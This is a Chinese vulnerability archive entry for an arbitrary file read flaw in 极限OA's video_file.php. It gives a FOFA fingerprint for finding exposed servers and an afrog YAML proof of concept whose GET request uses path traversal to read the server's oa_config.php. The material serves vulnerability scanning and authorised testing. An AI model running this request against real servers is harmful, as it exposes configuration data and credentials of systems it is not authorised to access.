---
title: 'jixian-oa-video-file-file-read: 极限OA video_file.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 极限OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jixian-oa-video-file-file-read.yaml
biupoc_url: https://poc.biu.life/ti/uxa1n-csLxMoECaFjf_EHV8jDkKnhTUdHIEFbgOyn7loF8kSVUVfdYfPXuR50Owj9FOY67UCDuv_92604hsNkG1s6EcMum7FhzuFUCPawAcmcu2HnjnBbAJouer6HSrIdg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%9E%81%E9%99%90OA/%E6%9E%81%E9%99%90OA%E6%8E%A5%E5%8F%A3video_file.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
---

# jixian-oa-video-file-file-read: 极限OA video_file.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uxa1n-csLxMoECaFjf_EHV8jDkKnhTUdHIEFbgOyn7loF8kSVUVfdYfPXuR50Owj9FOY67UCDuv_92604hsNkG1s6EcMum7FhzuFUCPawAcmcu2HnjnBbAJouer6HSrIdg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：极限OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

极限OA video_file.php存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感文件fofa: icon_hash="1967132225"

## PoC

```yaml
id: jixian-oa-video-file-file-read

info:
  name: 极限OA video_file.php 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |
    极限OA video_file.php存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器敏感文件
    fofa: icon_hash="1967132225"
  tags: jixian,oa,fileread
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php
    expression: response.status == 200 && response.body.bcontains(b'$ROOT_PATH') && response.body.bcontains(b'$ATTACH_PATH')
expression: r0()
```

独立文件：[`pocs/2025/2025_jixian-oa-video-file-file-read-极限oa-video-file-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_jixian-oa-video-file-file-read-极限oa-video-file-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jixian-oa-video-file-file-read.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%9E%81%E9%99%90OA/%E6%9E%81%E9%99%90OA%E6%8E%A5%E5%8F%A3video_file.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
